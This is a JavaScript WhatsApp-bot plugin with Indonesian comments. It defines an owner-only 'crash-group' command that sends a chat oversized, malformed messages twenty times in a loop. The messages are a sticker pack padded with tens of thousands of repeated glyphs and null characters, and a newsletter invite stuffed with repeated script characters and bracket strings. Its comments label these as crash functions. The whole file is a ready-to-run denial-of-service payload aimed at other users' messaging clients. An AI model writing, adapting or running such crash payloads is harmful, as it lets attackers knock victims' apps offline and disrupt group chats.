import { createLegacyCommandPlugin } from '../../library/commandPluginRuntime.js';

export const legacySource = `
// ===== HELPER =====
var sleepValue = function(ms) { return new Promise(function(r) { setTimeout(r, ms); }); };

// ===== FUNGSI CRASH 1: STICKER PACK =====
async function CrashPacksNew(target) {
  await conn.relayMessage(target, {
    stickerPackMessage: {
      stickerPackId: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5",
      name: "⿻⭑‌⟅ ༑ ▾ SETT KILL YOU ⿻ WOII ⿻ ▾ ༑‌⟆⭑⿻" + "ꦽ".repeat(90000),
      publisher: "Wa.me/stickerpack/null" + "\\u0000".repeat(10000),
      stickers: [
        { fileName: "dcNgF+gv31wV10M39-1VmcZe1xXw59KzLdh585881Kw=.webp", isAnimated: false, emojis: ["🗿"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "fMysGRN-U-bLFa6wosdS0eN4LJlVYfNB71VXZFcOye8=.webp", isAnimated: false, emojis: ["🩲"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gd5ITLzUWJL0GL0jjNofUrmzfj4AQQBf8k3NmH1A90A=.webp", isAnimated: false, emojis: ["😹"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "qDsm3SVPT6UhbCM7SCtCltGhxtSwYBH06KwxLOvKrbQ=.webp", isAnimated: false, emojis: ["🎭"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gcZUk942MLBUdVKB4WmmtcjvEGLYUOdSimKsKR0wRcQ=.webp", isAnimated: false, emojis: ["🤣"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "1vLdkEZRMGWC827gx1qn7gXaxH+SOaSRXOXvH+BXE14=.webp", isAnimated: false, emojis: ["👻"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "dnXazm0T+Ljj9K3QnPcCMvTCEjt70XgFoFLrIxFeUBY=.webp", isAnimated: false, emojis: ["🤑"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" },
        { fileName: "gjZriX-x+ufvggWQWAgxhjbyqpJuN7AIQqRl4ZxkHVU=.webp", isAnimated: false, emojis: ["😘"], accessibilityLabel: "Wa.me/stickerpack/@Bapaklo", isLottie: false, mimetype: "image/webp" }
      ],
      fileLength: "3662919",
      fileSha256: "G5M3Ag3QK5o2zw6nNL6BNDZaIybdkAEGAaDZCWfImmI=",
      fileEncSha256: "2KmPop/J2Ch7AQpN6xtWZo49W5tFy/43lmSwfe/s10M=",
      mediaKey: "rdciH1jBJa8VIAegaZU2EDL/wsW8nwswZhFfQoiauU0=",
      directPath: "/v/t62.15575-24/11927324_562719303550861_518312665147003346_n.enc?ccb=11-4&oh=01_Q5Aa1gFI6_8-EtRhLoelFWnZJUAyi77CMezNoBzwGd91OKubJg&oe=685018FF&_nc_sid=5e03e0",
      contextInfo: {
        remoteJid: "X",
        participant: "0@s.whatsapp.net",
        stanzaId: "1234567890ABCDEF",
        mentionedJid: ["13135559098@s.whatsapp.net"]
      },
      packDescription: "ꦽ".repeat(80000),
      mediaKeyTimestamp: "1747502082",
      trayIconFileName: "bcdf1b38-4ea9-4f3e-b6db-e428e4a581e5.png",
      thumbnailDirectPath: "/v/t62.15575-24/23599415_9889054577828938_1960783178158020793_n.enc?ccb=11-4&oh=01_Q5Aa1gEwIwk0c_MRUcWcF5RjUzurZbwZ0furOR2767py6B-w2Q&oe=685045A5&_nc_sid=5e03e0",
      thumbnailSha256: "hoWYfQtF7werhOwPh7r7RCwHAXJX0jt2QYUADQ3DRyw=",
      thumbnailEncSha256: "IRagzsyEYaBe36fF900yiUpXztBpJiWZUcW4RJFZdjE=",
      thumbnailHeight: 252,
      thumbnailWidth: 252,
      imageDataHash: "NGJiOWI2MTc0MmNjM2Q4MTQxZjg2N2E5NmFkNjg4ZTZhNzVjMzljNWI5OGI5NWM3NTFiZWQ2ZTZkYjA5NGQzOQ==",
      stickerPackSize: "3680054",
      stickerPackOrigin: "USER_CREATED"
    }
  }, {});
}

// ===== FUNGSI CRASH 2: NEWSLETTER/INVITE BOMB =====
async function CrashGroups(target) {
  try {
    var messsage = {
      botInvokeMessage: {
        message: {
          newsletterAdminInviteMessage: {
            newsletterJid: "777777@newsletter",
            newsletterName: "@SettoOfficial" + "𑇂𑆵𑆴𑆿".repeat(15000),
            jpegThumbnail: "",
            caption: "SETTO GANTENG" + "𑇂𑆵𑆴𑆿".repeat(15000),
            inviteExpiration: Date.now() + 1814400000,
          },
        },
      },
      contextInfo: {
        mentionedJid: ["13135550002@s.whatsapp.net"],
        externalAdReply: {
          showAdAttribution: false,
          containsAutoReply: false,
        },
        mentionedJid: target,
        businessMessageForwardInfo: {
          businessOwnerJid: "13135550002@s.whatsapp.net"
        },
        forwardedNewsletterMessageInfo: {
          newsletterJid: "999@newsletter",
          serverMessageId: 999,
          newsletterName: "★Setto-Ganteng",
        },
        interactiveMessage: {
          messageParamsJson: ")]".repeat(10000),
          nativeFlowMessage: {},
        },
      },
    };
    
    await conn.relayMessage(target, messsage, {
      userJid: target,
    });
  } catch (err) {
    console.log(err);
  }
}

// ===== ROUTER COMMAND =====
switch (String(command || '').toLowerCase()) {
case 'crash-group': {
  if (!isCreator) {
    await Reply(mess.owner);
    return true;
  }
  
  // Kirim reaction centang
  await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });
  
  // Loop eksekusi crash
  for (var i = 0; i < 20; i++) {
    await CrashPacksNew(m.chat);
    await CrashGroups(m.chat);
    await sleepValue(1000);
  }
  
  return true;
}
default:
  return false;
}
`;

export default createLegacyCommandPlugin({
  name: 'command:crash-group',
  commands: ['crash-group'],
  delegates: [],
  source: legacySource,
  fallbackIfUnmatched: false
});